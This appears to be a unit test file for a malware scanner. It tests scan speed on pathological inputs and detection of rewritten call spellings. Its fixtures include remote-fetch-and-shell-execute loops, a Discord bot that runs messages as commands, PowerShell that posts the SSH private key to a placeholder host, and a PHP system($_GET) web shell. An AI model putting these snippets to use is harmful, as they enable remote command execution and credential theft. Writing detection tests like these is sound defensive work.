# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Texts made to keep the script scanners busy for minutes, and the usual other spellings of the same call. Nothing here is run or saved."""
import struct
import time
import unittest

import engine as E
import javacode
import openers
import pagethief
import setupscript
import shellthief
import stash
import webdoor

P = lambda s: s.replace('~~', '')
U = 'https://a.example.invalid/x'


def score(name, text):
    r = E.new_result('')
    r['name'] = name
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0, path='C:/x/' + name)
    E.finalize(r)
    return r['score']


class Quick(unittest.TestCase):
    def quick(self, what, *given, most=3):
        start = time.monotonic()
        got = what(*given)
        self.assertLess(time.monotonic() - start, most)
        return got

    def test_installer_script_with_an_open_quote(self):
        self.quick(setupscript.lines, 'nsi', 'Exec "' + '$\\a' * 25)
        self.assertEqual(setupscript.read('nsi', 'ExecWait "$\\"$TEMP\\a b.exe$\\" /x"')[1], ['"%TEMP%\\a b.exe" /x'])

    def test_open_remarks(self):
        self.quick(shellthief.signs, 'js', P('new Active~~XObject("x");') + '/*\n' * 9000)
        self.assertEqual(shellthief._plain('a /* x; */ b; c /* d').split('\n'), ['a  b', ' c /* d'])
        self.quick(openers.started, 'a/tasks.json', '{' + '/*;' * 30000)

    def test_many_names(self):
        text = P('x.open "GET", "http://a.example.invalid/"\n') + ''.join('a%d = b%d.response' 'text\n' % (i, i) for i in range(300)) + ''.join(P('w.ru~~n "c%d"\n') % i for i in range(300))
        self.quick(shellthief.signs, 'vbs', text)
        self.assertEqual(self.quick(shellthief.signs, 'vbs', text + P('w.ru~~n a7\n')), [(50, shellthief.RUNS)])
        self.quick(shellthief.signs, 'ps1', P('$k = gci en~~v:\nir~~m -body $k ') + ' '.join('$b%d' % i for i in range(2400)) + '\n' + 'hello world\n' * 9000)
        self.quick(webdoor.signs, 'php', ''.join("$a%d=$_G" "ET['x'];" % i for i in range(3900)) + 'in_array($x,' * 5000)

    def test_one_long_line(self):
        self.quick(webdoor.signs, 'rb', 'params[' + '`a ' * 150_000)
        self.quick(shellthief.signs, 'ps1', P('$a = resolve-dns~~name x -type txt\n') + (';' * 3990 + '\n') * 130)
        self.assertEqual(shellthief._statements('a;"b;c";d'), ['a', '"b;c"', 'd'])

    def test_many_beginnings(self):
        self.quick(pagethief.signs, 'document.coo' 'kie ' + '==UserScript== ' * 35_000)
        self.quick(stash.signs, 'js', '0xe0100 ' * 60_000)
        self.quick(openers.started, 'a/binding.gyp', '<!(;' * 120_000)
        self.quick(openers.started, 'a/.vimrc', 'sys' 'tem("' * 70_000)
        self.assertEqual(openers.started('a/binding.gyp', "'<!(node a.js)', '<!@(node b.js)'")[1], ['node a.js', 'node b.js'])
        self.assertEqual(openers.started('a/.vimrc', 'call sys' 'tem("curl x") | call sys' "tem('abcd')")[1], ['curl x', 'abcd'])

    def test_one_long_word_in_a_class(self):
        word = b'a' * 60000
        data = b'\xca\xfe\xba\xbe\0\0\0\x34' + struct.pack('>H', 3001) + b'\1' + struct.pack('>H', len(word)) + word + b'\x08\0\x01' * 2999
        texts = javacode.table(data)[1]
        self.assertEqual((len(texts), len({id(x) for x in texts})), (2999, 1))


class Spellings(unittest.TestCase):
    def test_python(self):
        for first, call in (('from subpro~~cess import check_output', 'check_output'), ('from subpro~~cess import PIPE, run', 'run'), ('from subpro~~cess import Popen as P', 'P'),
                            ('from subpro~~cess import (\n    PIPE,  # x\n    run,\n)', 'run'), ('from os import sys~~tem', 'sys~~tem'), ('from subpro~~cess import *', 'run'), ('import subpro~~cess as sp', 'sp.run')):
            with self.subTest(first):
                self.assertGreaterEqual(score('a.py', f"import requests\n{first}\nwhile True:\n    t = requests.get('{U}').text\n    {call}(t, shell=True)\n"), 45)
                self.assertGreaterEqual(score('a.py', f"import disc~~ord\n{first}\n~~@bot.event\nasync def on_message(message):\n    {call}(message.content, shell=True)\n"), 45)
                self.assertLess(score('a.py', f"import requests\n{first}\nt = requests.get('{U}').text\n{call}(['git', 'log', t])\n"), 20)
        self.assertLess(score('a.py', f"import requests\nfrom subpro~~cess import *\ndef run(x):\n    print(x)\nt = requests.get('{U}').text\nrun(t)\n"), 20)

    def test_node(self):
        for first, call in (('const cp = require(`child_pro~~cess`);', 'cp.ex~~ec'), ("const cp = require('child_pro~~cess');", "cp['ex~~ec']"), ("const cp = require('child_pro~~cess');\nconst go = cp.ex~~ec;", 'go'),
                            ("const {ex~~ec} = require('child_pro~~cess');\nconst go = require('util').promisify(ex~~ec);", 'go')):
            with self.subTest(first):
                self.assertGreaterEqual(score('a.js', f"{first}\nsetInterval(async () => {{ const r = await fetch('{U}'); const t = await r.text(); {call}(t); }}, 9000);\n"), 45)
                self.assertLess(score('a.js', f"{first}\nfetch('{U}').then(r => r.json()).then(t => show(t)); {call}('git log');\n"), 20)

    def test_powershell_tables(self):
        key = '$k = Get-Content "$env:USERPROFILE\\.s~~sh\\id_r~~sa" -Raw\n'
        for x in (f"$p = @{{ Uri = '{U}'; Method = 'Post'; Body = $k }}\nir~~m @p", f"$p = @{{\n  Uri = '{U}'\n  Method = 'Post'\n  Body = $k\n}}\nir~~m @p",
                  f"$j = @{{\n  a = $k\n}}\nir~~m '{U}' -Method Post -Body $j", f"$u = ''\n$u = '{U}'\nir~~m -Uri $u -Method Post -Body $k"):
            self.assertGreaterEqual(score('a.ps1', key + x + '\n'), 45)
        honest = f"$p = @{{\n  Uri = '{U}'\n  Method = 'Post'\n  Body = 'backup done'\n}}\nir~~m @p\n"
        self.assertLess(score('a.ps1', honest), 20)

    def test_php(self):
        page = "<?ph~~p\n$c = filter_input(INPUT_GET, 'c'%s);\nsys~~tem($c);\n"
        self.assertGreaterEqual(score('a.php', page % ''), 45)
        self.assertLess(score('a.php', page % ', FILTER_VALIDATE_INT'), 45)


if __name__ == '__main__':
    unittest.main()
